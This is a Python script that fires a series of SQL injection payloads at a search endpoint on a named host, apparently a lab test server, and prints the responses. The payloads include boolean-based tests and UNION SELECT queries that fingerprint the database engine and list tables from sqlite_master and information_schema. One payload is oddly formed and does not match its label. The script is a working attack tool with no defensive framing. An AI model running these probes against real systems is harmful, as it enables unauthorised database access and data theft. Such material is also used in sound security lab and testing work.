
import urllib.parse
import urllib.request

BASE = "http://cns-test.idlab.uantwerpen.be:50013/search?q="

PROBES = [
    ("baseline", "test"),
    ("single_quote", "'"),
    ("bool_true_dash", " q=' OR '1'='1"),
    ("bool_false_dash", "' AND 1=2--"),
    ("bool_true_hash", "' AND 1=1#"),
    ("sqlite_version_1col", "' UNION SELECT sqlite_version()--"),
    ("sqlite_version_2col", "' UNION SELECT sqlite_version(), NULL--"),
    ("pg_mysql_version_1col", "' UNION SELECT version()--"),
    ("pg_mysql_version_2col", "' UNION SELECT version(), NULL--"),
    ("mssql_at_version_1col", "' UNION SELECT @@version--"),
    ("sqlite_master_2col", "' UNION SELECT name, sql FROM sqlite_master--"),
    ("info_schema_1col", "' UNION SELECT table_name FROM information_schema.tables--"),
]


def search(payload: str) -> tuple[int | str, str]:
    url = BASE + urllib.parse.quote(payload)
    try:
        with urllib.request.urlopen(url, timeout=10) as resp:
            return resp.status, resp.read().decode("utf-8", errors="replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", errors="replace")
    except Exception as e:
        return "ERR", str(e)


for label, payload in PROBES:
    status, body = search(payload)
    snippet = " ".join(body.split())[:160]
    print(f"[{label}] status={status} len={len(body)} | {snippet}")